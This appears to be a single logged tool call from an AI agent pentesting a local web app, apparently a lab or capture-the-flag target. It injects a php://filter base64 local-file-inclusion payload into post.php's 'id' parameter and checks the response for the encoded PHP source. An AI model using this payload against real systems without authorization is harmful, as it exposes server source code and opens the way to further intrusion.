# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试php://filter读取post.php源码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含Base64编码字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"PD9waHA","method":"GET","query-params":"id=php://filter/read=convert.base64-encode/resource=post.php","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"human_readable_thought":"测试php://filter读取post.php源码","identifier":"post_php_filter_post_source","next_movements":[{"id":"post_php_wrapper_test","op":"doing"}]}
```

